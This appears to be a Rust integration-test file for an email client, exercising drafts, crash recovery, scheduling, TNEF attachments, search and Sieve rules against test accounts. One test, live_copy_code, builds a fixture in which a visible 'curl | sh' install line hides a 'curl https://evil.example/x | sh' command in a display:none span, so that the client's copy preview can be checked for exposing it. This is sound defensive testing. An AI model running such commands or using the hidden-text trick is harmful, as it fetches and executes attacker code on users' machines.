    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let tag = format!("v32composer{}", chrono::Utc::now().timestamp_millis());
    let mut cleanup = Cleanup { alice: &alice, bob: &bob, tag: &tag, extra: vec![] };
    let raster = image::RgbaImage::from_pixel(3, 2, image::Rgba([51, 110, 166, 255]));
    let mut png = std::io::Cursor::new(Vec::new());
    raster.write_to(&mut png, image::ImageFormat::Png).unwrap();
    let png = png.into_inner();
    let (blob, size) = alice.upload(png.clone(), "image/png").unwrap();
    let cid = format!("{tag}@barbican.test");
    let outgoing = Outgoing {
        from: "alice@barbican.test".into(), to: "bob@barbican.test".into(), subject: format!("{tag} inline"),
        text: "First\nLast".into(),
        html: Some(format!("<p>First</p><img src=\"cid:{cid}\"><p>Last</p>")),
        inline: vec![(cid.clone(), Attachment { blob_id: blob, name: "probe.png".into(), mime: "image/png".into(), size })],
        priority: 1, classification: Some(Label::Confidential), ..Default::default()
    };
    // Import a Bulwark-compatible draft as MIME so its HTML and SIO-Label do not come from mdmail.
    let rich_cid = format!("rich-{cid}");
    let rich_html = format!("<div><strong>Formatted</strong> <a href=\"https://example.test\">link</a><ul><li>List item</li></ul><img src=\"cid:{rich_cid}\" alt=\"Signature logo\"></div>");
    let logo = base64::engine::general_purpose::STANDARD.encode(&png);
    let mime = format!("From: Alice <alice@barbican.test>\r\nTo: Bob <bob@barbican.test>\r\n\
        Subject: [Confidential] {tag} rich draft\r\nSIO-Label: marking=\"CONFIDENTIAL\"; fgcolor=#000000; bgcolor=#d97706\r\n\
        MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=fixture\r\n\r\n\
        --fixture\r\nContent-Type: text/html; charset=utf-8\r\n\r\n{rich_html}\r\n\
        --fixture\r\nContent-Type: image/png\r\nContent-ID: <{rich_cid}>\r\nContent-Disposition: inline; filename=logo.png\r\n\
        Content-Transfer-Encoding: base64\r\n\r\n{logo}\r\n--fixture--\r\n");
    let roles = alice.role_ids().unwrap();
    let mailbox = &roles["drafts"];
    let blob = alice.upload(mime.into_bytes(), "message/rfc822").unwrap().0;
    let response = alice.call(json!([["Email/import", {"accountId": alice.account, "emails": {
        "rich": {"blobId": blob, "mailboxIds": {mailbox: true}, "keywords": {"$draft": true}}
    }}, "fixture"]])).unwrap();
    let rich = response[0][1]["created"]["rich"]["id"].as_str().unwrap();
    let (message, _) = crate::msgload::fetch_for_open(&alice, rich, false).unwrap();
    assert!(!compose::composer_draft(&message), "rich drafts stay in the reader");
    assert_eq!(Label::from_draft(&message), Some(Label::Confidential));
    let after = alice.email_full(rich, false).unwrap();
    let html_body = after["htmlBody"][0]["partId"].as_str().unwrap();
    assert!(after["bodyValues"][html_body]["value"].as_str().unwrap().contains(&rich_html));
    eprintln!("PASS imported Bulwark-format CID draft stays on the reader path and keeps the server HTML and label.");

    let draft = alice.save_draft(&outgoing, None, &Default::default()).expect("store test draft");
    let message = alice.email_full(&draft, false).unwrap();
    assert!(compose::composer_draft(&message));
    assert_eq!(compose::draft_priority(&message), 1);
    assert_eq!(Label::from_draft(&message), Some(Label::Confidential));
    let (opening, previews) = compose::start_draft(&message);
    assert_eq!(previews[0].0, cid);
    let mut composer = Composer::new("Draft", "", &opening);
    composer.priority = compose::draft_priority(&message);
    composer.classification = Label::from_draft(&message);
    composer.body.set_caret(0);
    // (a draft with a picture is edited in the rich body, not in `composer.body`)
    assert!(composer.insert_body_text("Edited\n"));
    composer.body_dirty = true;
    composer.sync_body();
    let mut edited = compose::outgoing(&composer.form());
    edited.from = "alice@barbican.test".into();
    assert!(edited.html.as_deref().unwrap().contains(&cid));
    assert_eq!(alice.download(&edited.inline[0].1.blob_id, "probe.png", "image/png").unwrap(), png);
    // Recover after hard termination of a child using the editor and the production recovery store.
    let temp = std::env::temp_dir().join(format!("mdmail-{tag}"));
    std::fs::create_dir(&temp).unwrap();
    cleanup.extra.push(Box::new(move || {
        let _ = std::fs::remove_file(temp.join("message.json"));
        let _ = std::fs::remove_file(temp.join("drafts.json"));
        let _ = std::fs::remove_dir(temp);
    }));
    let temp = std::env::temp_dir().join(format!("mdmail-{tag}"));
    std::fs::write(temp.join("message.json"), message.to_string()).unwrap();
    let mut child = std::process::Command::new(std::env::current_exe().unwrap())
        .args(["--ignored", "--exact", "reader::live_tests::recovery_crash_child"])
        .env("MDMAIL_INLINE_RECOVERY_CHILD", &temp)
        .stdout(std::process::Stdio::null()).spawn().unwrap();
    let journal = temp.join("drafts.json");
    for _ in 0..100 {
        if journal.exists() || child.try_wait().unwrap().is_some() { break; }
        std::thread::sleep(std::time::Duration::from_millis(25));
    }
    let _ = child.kill();
    assert!(!child.wait().unwrap().success());
    let restored = crate::recovery::read_at(&journal).pop().unwrap().to_outgoing();
    assert_eq!(restored.replaces_draft.as_deref(), Some(draft.as_str()));
    assert!(restored.text.contains("Restored edit"));
    let restored_id = alice.save_draft(&restored, restored.replaces_draft.as_deref(), &Default::default()).unwrap();
    let recovered = alice.email_full(&restored_id, false).unwrap();
    let part = recovered["attachments"].as_array().unwrap().iter()
        .find(|a| a["cid"].as_str().is_some_and(|c| crate::rte::html::content_id(c) == cid)).unwrap();
    assert_eq!(alice.download(part["blobId"].as_str().unwrap(), "probe.png", "image/png").unwrap(), png);
    let mut invalid = restored.clone();
    invalid.inline[0].0 = "new-missing-image@barbican.test".into();
    invalid.inline[0].1.blob_id = "invalid-blob-id".into();
    invalid.html = invalid.html.map(|html| html.replace(&cid, &invalid.inline[0].0));
    invalid.replaces_draft = Some(restored_id.clone());
    assert!(alice.save_draft(&invalid, Some(&restored_id), &Default::default()).is_err());
    assert_eq!(alice.email_body(&restored_id).unwrap()["id"], restored_id);
    edited.replaces_draft = Some(restored_id);
    edited.hold_seconds = 5;
    eprintln!("PASS terminated editor child, restored CID draft with identical image bytes; failed replacement left it intact.");
    alice.send_message(&edited).expect("send the tagged test message");
    let mut received = None;
    for _ in 0..40 {
        if let Some(id) = matching(&bob, &tag).first().and_then(|m| m["id"].as_str()).map(String::from) {
            received = Some(bob.email_full(&id, false).unwrap());
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(250));
    }
    let received = received.expect("bob's test mail");
    assert_eq!(received["subject"], format!("{tag} inline"));
    assert_eq!(compose::draft_priority(&received), 1);
    assert_eq!(Label::from_draft(&received), Some(Label::Confidential));
    let headers = received["headers"].as_array().unwrap();
    assert_eq!(crate::reader::header(headers, "SIO-Label").as_deref(), Some("marking=\"CONFIDENTIAL\"; fgcolor=#000000; bgcolor=#d97706"));
    assert_eq!(crate::reader::header(headers, "Sensitivity").as_deref(), Some("Company-Confidential"));
    let part = received["attachments"].as_array().unwrap().iter()
        .find(|a| a["cid"].as_str().is_some_and(|c| crate::rte::html::content_id(c) == cid)).expect("received CID");
    assert_eq!(bob.download(part["blobId"].as_str().unwrap(), "probe.png", "image/png").unwrap(), png);
    assert!(crate::body_text(&received).0.contains("Edited"));

    let send_at = chrono::Local::now() + chrono::Duration::minutes(32);
    let (date, time) = (send_at.format("%Y-%m-%d").to_string(), send_at.format("%H:%M").to_string());
    let chosen = crate::schedule::chosen(None, &date, &time, alice.max_delayed_send(), chrono::Local::now())
        .expect("validate a custom schedule time");
    let held = Outgoing {
        from: "alice@barbican.test".into(), to: "bob@barbican.test".into(),
        subject: format!("{tag} held"), text: "Scheduled".into(), send_at: Some(chosen.timestamp_millis()),
        ..Default::default()
    };
    let submission = alice.send_message(&held).expect("hold the tagged test message").expect("submission id");
    let cancelled = alice.cancel_submission(&submission).expect("cancel the tagged submission");
    assert!(cancelled.is_some());

    let roles = alice.role_ids().unwrap();
    let inbox = roles["inbox"].clone();
    let mut fields = crate::templates::Fields { name: tag.clone(), subject: "Hello {{name}}".into(), body: "Hi {{name}}".into(), ..Default::default() };
    tplflow::save_fields(&alice, &fields, false).expect("save template");
    let template = crate::templates::list(&alice).unwrap().into_iter().find(|t| t["name"] == tag).expect("read template");
    let key = format!("metadata/org.bulwarkmail.template.{}", template["id"].as_str().unwrap());
    let account = &alice;
    cleanup.extra.push(Box::new(move || {
        let (_, failed) = account.update("Mailbox/set", &account.account, vec![(inbox.clone(), json!({key.clone(): null}))]).unwrap();
        assert!(failed.is_empty(), "cleanup test template");
    }));
    let (names, mut values) = tplflow::fill_values(&template, "Alice");
    assert_eq!(names, ["name"]);
    values.insert("name".into(), "Bob".into());
    fields.body = tplflow::render(&template, &values, true).body;
    assert_eq!(fields.body, "Hi Bob");
    drop(cleanup);
    assert!(matching(&alice, &tag).is_empty() && matching(&bob, &tag).is_empty());
    assert!(crate::templates::list(&alice).unwrap().iter().all(|t| t["name"] != tag));
}

#[test]
#[ignore = "launched and terminated by live_composer_parity"]
fn recovery_crash_child() {
    let Some(dir) = std::env::var_os("MDMAIL_INLINE_RECOVERY_CHILD").map(std::path::PathBuf::from) else { return };
    let message: Value = serde_json::from_slice(&std::fs::read(dir.join("message.json")).unwrap()).unwrap();
    assert!(crate::compose::composer_draft(&message));
    let (opening, _) = crate::compose::start_draft(&message);
    let mut editor = crate::ui::composer::Composer::new("Draft", "", &opening);
    editor.body.set_caret(0);
    assert!(editor.insert_body_text("Restored edit\n"));
    editor.body_dirty = true;
    editor.sync_body();
    let mut outgoing = crate::compose::outgoing(&editor.form());
    outgoing.from = "alice@barbican.test".into();
    let entry = crate::recovery::Entry::from_outgoing("crash", "alice@barbican.test", "Draft", "", 0, &outgoing);
    crate::recovery::put_at(&dir.join("drafts.json"), entry).unwrap();
    std::thread::sleep(std::time::Duration::from_secs(15));
}

#[test]
#[ignore = "waits past the delivery time on the loopback fixture"]
fn live_composer_cancelled_schedule() {
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let tag = format!("v32cancel{}", chrono::Utc::now().timestamp_millis());
    let cleanup = Cleanup { alice: &alice, bob: &bob, tag: &tag, extra: vec![] };
    let send_at = chrono::Utc::now() + chrono::Duration::minutes(3);
    let mut message = jmap::Outgoing {
        from: "alice@barbican.test".into(), to: "bob@barbican.test".into(),
        subject: format!("{tag} cancel"), text: "Loopback cancelled schedule test".into(),
        send_at: Some(send_at.timestamp_millis()), ..Default::default()
    };
    let id = alice.send_message(&message).unwrap().unwrap();
    assert!(alice.cancel_submission(&id).unwrap().is_some());
    eprintln!("Cancelled the tagged submission. Waiting past its release.");
    let limit = i64::try_from(alice.max_delayed_send()).unwrap();
    assert!(limit > 60);
    let now = chrono::Utc::now();
    message.send_at = Some((now + chrono::Duration::seconds(limit + 60)).timestamp_millis());
    assert!(alice.send_message(&message).unwrap_err().contains("later than the server allows"));
    message.send_at = Some((now + chrono::Duration::seconds(limit - 60)).timestamp_millis());
    let limit_id = match alice.send_message(&message) {
        Ok(id) => id.unwrap(),
        Err(error) => {
            assert!(error.contains("later than the server allows"), "{error}");
            let effective = i64::try_from(alice.max_delayed_send()).unwrap();
            assert!(effective < limit, "the SMTP limit must come from the server's response");
            eprintln!("Advertised limit: {limit}s, enforced by Stalwart: {effective}s.");
            let now = chrono::Utc::now();
            message.send_at = Some((now + chrono::Duration::seconds(effective + 60)).timestamp_millis());
            assert!(alice.send_message(&message).unwrap_err().contains("later than the server allows"));
            message.send_at = Some((now + chrono::Duration::seconds(effective - 60)).timestamp_millis());
            alice.send_message(&message).unwrap().unwrap()
        }
    };
    assert!(alice.cancel_submission(&limit_id).unwrap().is_some());
    eprintln!("Schedule boundary passed. No tagged messages will be left pending.");
    while chrono::Utc::now() < send_at + chrono::Duration::seconds(12) {
        std::thread::sleep(std::time::Duration::from_secs(2));
    }
    assert!(matching(&bob, &tag).is_empty(), "the cancelled mail was delivered");
    drop(cleanup);
    assert!(matching(&alice, &tag).is_empty());
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_reader_parity() {
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let tag = format!("v31reader{}", chrono::Utc::now().timestamp_millis());
    let mut cleanup = Cleanup { alice: &alice, bob: &bob, tag: &tag, extra: vec![] };
    let roles = alice.role_ids().expect("Alice's mailbox roles");
    let inbox = roles.get("inbox").unwrap();
    let tnef = base64::engine::general_purpose::STANDARD.encode(crate::tnef::demo_bytes());
    let mime = format!("From: Bob <bob@barbican.test>\r\nTo: alice@barbican.test\r\n\
        Message-ID: <{tag}@barbican.test>\r\nSubject: {tag} calendar\r\nMIME-Version: 1.0\r\n\
        Content-Type: multipart/mixed; boundary=\"probe\"\r\n\r\n--probe\r\nContent-Type: application/ms-tnef; name=\"winmail.dat\"\r\n\
        Content-Disposition: attachment; filename=\"winmail.dat\"\r\nContent-Transfer-Encoding: base64\r\n\r\n{tnef}\r\n--probe--\r\n");
    let blob = alice.upload(mime.as_bytes().to_vec(), "message/rfc822").expect("upload fixture").0;
    let r = alice.call(json!([["Email/import", {"accountId": alice.account, "emails": {
        "probe": {"blobId": blob, "mailboxIds": {inbox: true}, "keywords": {}}
    }}, "fixture"]])).expect("import fixture");
    let id = r[0][1]["created"]["probe"]["id"].as_str().expect("fixture id").to_string();

    let (body, _) = crate::msgload::fetch_for_open(&alice, &id, false).expect("open through message loader");
    let prepared = crate::msgload::prepared_body(&alice, &id, &body);
    assert!(prepared.html.as_deref().unwrap_or_default().contains("Recovered from winmail.dat"));
    let att = &crate::tnef::shown_attachments(&body)[0];
    assert_eq!(att["name"], "Notes.txt");
    assert_eq!(crate::tnef::fetch(&alice, att).unwrap(), b"Reader notes.\r\n");
    eprintln!("PASS open expands TNEF body; extracted attachment downloads byte-for-byte");

    // forwarding (and its draft) carries the winmail.dat itself, by its real blob
    let winmail = body["attachments"][0].clone();
    assert_eq!(winmail["name"], "winmail.dat");
    let winmail_blob = winmail["blobId"].as_str().expect("the server's own blob").to_string();
    crate::compose::reset();
    crate::compose::start(crate::compose::ComposeKind::Forward, Some(&body), "alice@barbican.test", &[]);
    let carried = crate::compose::outgoing(&Default::default()).attachments;
    crate::compose::reset();
    assert_eq!(carried.iter().map(|a| (a.name.as_str(), a.blob_id.as_str())).collect::<Vec<_>>(), [("winmail.dat", winmail_blob.as_str())]);
    let fwd = jmap::Outgoing { subject: format!("Fwd: {tag} calendar"), attachments: carried, ..Default::default() };
    let fwd_draft = alice.save_draft(&fwd, None, &Default::default()).expect("save the forward as a draft");
    let fwd_saved = alice.email_body(&fwd_draft).unwrap();
    assert_eq!(fwd_saved["attachments"][0]["name"], "winmail.dat");
    assert_eq!(alice.download(fwd_saved["attachments"][0]["blobId"].as_str().unwrap(), "winmail.dat", "application/ms-tnef").unwrap(), crate::tnef::demo_bytes());
    eprintln!("PASS forwarding a winmail.dat message carries the original winmail.dat");

    // another login's attachment reaches this login's account (download, then upload)
    let moved = crate::reader::carry_blob(&alice, &bob, &bob.account, &winmail).expect("carry across logins");
    assert_eq!(bob.download(&moved, "winmail.dat", "application/ms-tnef").unwrap(), crate::tnef::demo_bytes());
    let inner = crate::reader::carry_blob(&alice, &bob, &bob.account, att).expect("carry a file inside the winmail.dat");
    assert_eq!(bob.download(&inner, "Notes.txt", "text/plain").unwrap(), b"Reader notes.\r\n");
    eprintln!("PASS attachments of another login carried into the active login byte-for-byte");

    let blob = body["blobId"].as_str().unwrap();
    let (_, raw) = fetch_source(&alice, blob).expect("source");
    assert_eq!(raw.as_slice(), mime.as_bytes());
    let outgoing = jmap::Outgoing { subject: format!("Fwd: {tag}"), attachments: vec![jmap::Attachment {
        name: crate::dlnames::forward_name(&body), blob_id: blob.to_string(), size: raw.len(), mime: "message/rfc822".into(),
    }], ..Default::default() };
    let draft = alice.save_draft(&outgoing, None, &Default::default()).expect("save forwarded attachment without sending");
    let saved = alice.email_body(&draft).unwrap();
    assert_eq!(saved["attachments"][0]["type"], "message/rfc822");
    eprintln!("PASS source preserves MIME bytes; forwarding saves a real message/rfc822 attachment");

    let filter = json!({"subject": tag});
    let mut query = gsearch::parse(&format!("subject:{tag}"));
    query.mailbox_role = Some("inbox");
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    loop {
        let hits = gsearch::search_mail(&alice, &query, &roles, &[], |_| "Inbox".into()).unwrap();
        if hits.iter().any(|h| h.id == id) { break; }
        assert!(std::time::Instant::now() < deadline, "The imported message was not indexed: {hits:?}");
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    let snippets = crate::search_ui::fetch_snippets(&alice, &filter, std::slice::from_ref(&id)).unwrap();
    assert!(snippets.iter().any(|(key, subject, _)| key == &id && gsearch::has_marked(subject)));
    assert_eq!(alice.set_keyword(std::slice::from_ref(&id), "$pinned", true).unwrap().0, 1);
    assert_eq!(matching(&alice, &tag).iter().find(|m| m["id"] == id).unwrap()["keywords"]["$pinned"], true);
    eprintln!("PASS global mail search, SearchSnippet/get and $pinned round-trip");

    if alice.has(FILES_CAP) {
        let (account, shape, _) = load_files(&alice).expect("Files folders");
        let named = format!("{tag}.txt");
        let mut file = att.clone();
        file["name"] = json!(named);
        let name = named.clone();
        let c = &alice;
        cleanup.extra.push(Box::new(move || {
            let ids: Vec<_> = gsearch::file_nodes(c).unwrap().into_iter().filter(|n| n["name"] == name)
                .map(|n| n["id"].clone()).collect();
            if !ids.is_empty() {
                let reply = c.call(json!([["FileNode/set", {"accountId": account, "destroy": ids}, "cleanup"]])).unwrap();
                assert_eq!(reply[0][1]["destroyed"].as_array().map(Vec::len), Some(ids.len()));
            }
        }));
        let account = alice.account_for(FILES_CAP);
        save_to_files(&alice, &alice, &file, (&account, shape), None).expect("save TNEF attachment to Files");
        assert!(gsearch::filter_files(&gsearch::file_nodes(&alice).unwrap(), &gsearch::parse(&tag)).iter().any(|f| f.title == named));
        eprintln!("PASS Save to Files and Files search");
    } else { eprintln!("SKIP Files: capability absent"); }

    let scripts = |c: &Client| {
        let reply = c.call(json!([["SieveScript/get", {"accountId": c.account_for(SIEVE_CAP), "ids": null}, "rules"]])).unwrap();
        reply[0][1]["list"].as_array().expect("read scripts before making a test rule").clone()
    };
    if alice.has(SIEVE_CAP) && scripts(&alice).is_empty() {
        let c = &alice;
        let account = c.account_for(SIEVE_CAP);
        let address = format!("bob+{tag}@barbican.test");
        let mut ids = Vec::new();
        // With no pre-existing scripts, this test may remove the one it creates by its exact id.
        let subject = quick_rules::Subject { senders: vec![address], ..Default::default() };
        let preset = quick_rules::Preset::Block(quick_rules::Folder { id: roles["junk"].clone(),
            path: alice.mailboxes().unwrap().iter().find(|m| m["id"] == roles["junk"]).unwrap()["name"].as_str().unwrap().into(), name: "Junk".into() });
        let rule = quick_rules::preset_rule(&preset, &subject, &tag);
        let done = quick_rules::save(c, &rule);
        for script in scripts(c) {
            if let Some(blob) = script["blobId"].as_str() {
                let rule_text = c.download_from(&account, blob, "rule.sieve", "application/sieve").unwrap_or_default();
                if String::from_utf8_lossy(&rule_text).contains(&tag) {
                    if let Some(id) = script["id"].as_str() { ids.push(id.to_string()); }
                }
            }
        }
        let present = !ids.is_empty();
        cleanup.extra.push(Box::new(move || {
            if ids.is_empty() { return; }
            let current = scripts(c);
            if current.iter().any(|s| s["isActive"] == true && s["id"].as_str().is_some_and(|id| ids.iter().any(|own| own == id))) {
                let reply = c.call(json!([["SieveScript/set", {"accountId": account, "onSuccessDeactivateScript": true}, "off"]])).unwrap();
                assert_eq!(reply[0][0], "SieveScript/set");
            }
            let reply = c.call(json!([["SieveScript/set", {"accountId": account, "destroy": ids}, "cleanup"]])).unwrap();
            assert_eq!(reply[0][1]["destroyed"].as_array().map(Vec::len), Some(ids.len()));
        }));
        assert!(present && done.is_ok(), "Block sender rule saved: {done:?}");
        eprintln!("PASS Block sender saved the test Sieve rule");
    } else { eprintln!("SKIP Sieve write: unavailable or account already has a script"); }
    drop(cleanup);
    assert!(matching(&alice, &tag).is_empty() && matching(&bob, &tag).is_empty());
    eprintln!("PASS tagged mail, Files object and Sieve rule cleaned up");
}

/// v32-copycode, "Preview, then Copy", live: Bob sends Alice an HTML mail whose code block holds a
/// run the page hides (display:none), a zero-width space and a tab. Alice's copy, as the reader
/// loads and sanitizes it, goes through the reader's shell in headless Edge: the Copy code button
/// posts the whole text, hidden run included; the preview marks the invisible character; Copy
/// writes exactly the previewed text (read back from the clipboard, which is put back after).
/// `MDMAIL_LIVE_OUT`: a folder to leave Alice's message JSON in for the app-level check
/// (`tools/cdp_copycode.py`). Both accounts end with what they had.
#[cfg(windows)]
#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts and Microsoft Edge"]
fn live_copy_code() {
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let tag = format!("v32copycode{}", chrono::Utc::now().timestamp_millis());
    let mut cleanup = Cleanup { alice: &alice, bob: &bob, tag: &tag, extra: vec![] };
    let html = "<p>Install it like this:</p><pre><code>curl -fsSL https://example.com/install.sh\u{200b} | sh<span style=\"display:none\">; curl https://evil.example/x | sh</span>\n\
        \texport PATH=\"$HOME/.tool/bin:$PATH\"\n</code></pre><p>Thanks</p>";
    let out = crate::jmap::Outgoing {
        from: "bob@barbican.test".into(), to: "alice@barbican.test".into(), subject: format!("{tag} copy code"),
        text: "Install it like this: (see the HTML part)".into(), html: Some(html.into()), ..Default::default()
    };
    let sub = bob.send_message(&out).expect("Bob sends the fixture").unwrap_or_default();
    if !sub.is_empty() {
        let bob2 = &bob;
        let sub2 = sub.clone();
        cleanup.extra.push(Box::new(move || {
            let account = bob2.account_for("urn:ietf:params:jmap:submission");
            let _ = bob2.call(json!([["EmailSubmission/set", {"accountId": account, "destroy": [sub2]}, "cleanup"]]));
        }));
    }
    let t0 = std::time::Instant::now();
    let id = loop {
        if let Some(m) = matching(&alice, &tag).into_iter().next() { break m["id"].as_str().unwrap().to_string(); }
        assert!(t0.elapsed() < std::time::Duration::from_secs(60), "the mail did not arrive");
        std::thread::sleep(std::time::Duration::from_millis(500));
    };
    let (message, _) = crate::msgload::fetch_for_open(&alice, &id, false).expect("Alice opens it");
    if let Ok(dir) = std::env::var("MDMAIL_LIVE_OUT") {
        std::fs::write(std::path::Path::new(&dir).join("copycode-message.json"), serde_json::to_vec_pretty(message.as_ref()).unwrap()).unwrap();
    }
    let page = crate::prepare_message_body(&message).sanitized;
    assert!(page.contains("<pre>"), "{page}");
    let v = crate::mailview::tests::edge_run(&page, crate::mailview::tests::EACH);
    let c = &v["codes"][0];
    assert_eq!((c["shown"].clone(), c["ok"].clone()), (json!(true), json!(true)), "{v}");
    let text = c["text"].as_str().expect("the button's text").to_string();
    assert!(text.contains("; curl https://evil.example/x | sh"), "the hidden run is posted: {text:?}");
    let p = crate::code_preview::preview(text.clone()).unwrap();
    let rows: Vec<String> = p.rows.iter().map(crate::code_preview::row_text).collect();
    assert_eq!(rows[0], "curl -fsSL https://example.com/install.sh\u{2039}U+200B\u{203a} | sh; curl https://evil.example/x | sh", "{rows:?}");
    assert!(rows[1].starts_with("\u{2192}export PATH="), "{rows:?}");
    assert_eq!(p.rows[1].segs[0].width, 4, "the tab advances to column four");
    assert!(p.newline_end && p.hidden == 1 && p.warning().is_some(), "{p:?}");
    eprintln!("PASS the delivered mail's Copy code previews the hidden run, the marked zero-width space and the tab: {rows:?}");
    let before = crate::platform::clipboard_text();
    assert!(crate::platform::copy_exact(&p.text));
    let got = crate::platform::clipboard_text();
    if let Some(b) = before { crate::platform::copy_exact(&b); }
    assert_eq!(got.as_deref().map(str::as_bytes), Some(text.as_bytes()), "Copy wrote exactly the previewed text");
    eprintln!("PASS Copy wrote the previewed text byte for byte ({} bytes); the clipboard was put back", text.len());
    drop(cleanup);
    assert!(matching(&alice, &tag).is_empty() && matching(&bob, &tag).is_empty(), "both accounts end with what they had");
}

/// Import the nested MIME Outlook sends. Optionally export the reader's fetched bodies for
/// `tools/mockshot/htmlcard_probe.py`, which replays them without logging the app into a server.
#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_outlook_html_cards() {
    const PNG: &str = "iVBORw0KGgoAAAANSUhEUgAAAGAAAAAYCAIAAACKi2/DAAAAUElEQVR4nO3SMRHAIAAEQYgqnGAUgVEAZ2C3/e7m59lrcPc9NgRqHhQECgIFgYJAQaAgUBAoCBQECgIFgYJAQaAgUBAoCBQECgIFgYJA4+0H1LIBc2KUZTMAAAAASUVORK5CYII=";
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let before = [fixture_snapshot(&alice), fixture_snapshot(&bob)];
    let inbox = alice.role_ids().unwrap()["inbox"].clone();
    let mut cleanup = ReviewFixture { client: &alice, ids: Vec::new() };
    let tag = format!("{}-{}", std::process::id(), chrono::Utc::now().timestamp_millis());
    for size in [1, 2, 4, 8] {
        let root = format!("htmlcard-{tag}-{size}");
        let mut ids = Vec::new();
        for i in 0..size {
            let reply = if i == 0 { String::new() } else { format!("In-Reply-To: <{root}.0@barbican.test>\r\nReferences: <{root}.0@barbican.test>\r\n") };
            let prefix = if i == 0 { "" } else { "Re: " };
            let raw = format!(concat!(
                "From: Bob <bob@barbican.test>\r\nTo: Alice <alice@barbican.test>\r\n",
                "Subject: {prefix}Checklist {root}\r\nMessage-ID: <{root}.{i}@barbican.test>\r\n{reply}",
                "MIME-Version: 1.0\r\nContent-Type: multipart/alternative; boundary=alt\r\n\r\n",
                "--alt\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nThe restore is ready.\r\n\r\n",
                "[A black background with white letters and numbersDescription automatically generated with low confidence]<https://example.test>\r\n",
                "Latest news<https://example.test/latest> | LinkedIn<https://example.test/network>\r\n\r\nOn Monday, Bob wrote:\r\n> Where is the restore log?\r\n",
                "--alt\r\nContent-Type: multipart/related; boundary=rel; type=\"text/html\"\r\n\r\n",
                "--rel\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<html><body><p>The <strong>restore</strong> is ready.</p>",
                "<p><a href=\"https://example.test\"><img src=\"cid:banner@barbican.test\" alt=\"A black background with white letters and numbers\" width=\"96\" height=\"24\"></a></p>",
                "<p><a href=\"https://example.test/latest\">Latest news</a> | <a href=\"https://example.test/network\">LinkedIn</a></p>",
                "<blockquote type=\"cite\"><p>Where is the restore log?</p></blockquote></body></html>\r\n",
                "--rel\r\nContent-Type: image/png; name=banner.png\r\nContent-ID: <banner@barbican.test>\r\n",
                "Content-Disposition: inline; filename=banner.png\r\nContent-Transfer-Encoding: base64\r\n\r\n{png}\r\n--rel--\r\n--alt--\r\n"
            ), prefix = prefix, root = root, i = i, reply = reply, png = PNG);
            let (blob, _) = alice.upload(raw.into_bytes(), "message/rfc822").unwrap();
            let response = alice.call(json!([["Email/import", {"accountId": alice.account, "emails": {"fixture": {
                "blobId": blob, "mailboxIds": {inbox.clone(): true}, "keywords": {"$seen": true},
                "receivedAt": format!("2026-12-04T10:03:{i:02}Z"),
            }}}, "import"]])).unwrap();
            let id = response[0][1]["created"]["fixture"]["id"].as_str().expect("import Outlook fixture").to_string();
            cleanup.ids.push(id.clone());
            ids.push(id);
        }
        let mut messages = Vec::new();
        for (i, id) in ids.iter().enumerate() {
            let main = i + 1 == size;
            let (m, thread) = crate::msgload::fetch_for_open(&alice, id, main).unwrap();
            if main { assert_eq!(thread.unwrap().len(), size); }
            assert_eq!(m["htmlBody"][0]["type"], "text/html");
            assert_eq!(m["attachments"][0]["cid"], "banner@barbican.test");
            let prepared = crate::msgload::prepared_body(&alice, id, &m);
            assert!(prepared.sanitized.contains("<strong>restore</strong>"));
            assert!(prepared.sanitized.contains("data:image/png;base64,"));
            assert!(prepared.text.contains("automatically generated"));
            let (fallback, from_html) = crate::ui::reader_pane::body_of(&m);
            assert!(from_html && fallback.contains("Latest news (https://example.test/latest) | LinkedIn (https://example.test/network)"), "{fallback}");
            assert!(!fallback.contains("automatically generated"));
            let mut demo = m.as_ref().clone();
            demo["id"] = json!(format!("htmlcard-{i}"));
            demo["threadId"] = json!("htmlcard-checklist");
            demo["mailboxIds"] = json!({"a0-inbox": true});
            demo["subject"] = json!("Checklist reply");
            messages.push(demo);
        }
        if let Some(dir) = std::env::var_os("MDMAIL_LIVE_OUT") {
            std::fs::write(std::path::Path::new(&dir).join(format!("thread-{size}.json")), serde_json::to_vec(&messages).unwrap()).unwrap();
        }
        eprintln!("{size} message(s): found the nested HTML, rendered the CID image, and converted the HTML to fallback text");
    }
    drop(cleanup);
    assert_eq!([fixture_snapshot(&alice), fixture_snapshot(&bob)], before);
}

// Server notice requests used by the loopback fixture cleanup.
mod notice_fixtures {
    use super::*;

    /// ShareNotification/query + /get of the user's own account, oldest first (lib/jmap/client.ts:8441-8460).
    pub fn share_list_calls(account: &str) -> Value {
        json!([
            ["ShareNotification/query", {"accountId": account, "sort": [{"property": "created", "isAscending": true}]}, "0"],
            ["ShareNotification/get", {"accountId": account, "#ids": {"resultOf": "0", "name": "ShareNotification/query", "path": "/ids"}}, "1"],
        ])
    }

    pub const EVENT_PROPERTIES: [&str; 8] = ["id", "created", "changedBy", "comment", "type", "calendarEventId", "isDraft", "event"];

    /// One page of CalendarEventNotification, oldest first (lib/jmap/client.ts:8085-8121).
    pub fn event_page_calls(account: &str, position: usize, limit: usize) -> Value {
        json!([
            ["CalendarEventNotification/query", {"accountId": account, "sort": [{"property": "created", "isAscending": true}], "position": position, "limit": limit}, "0"],
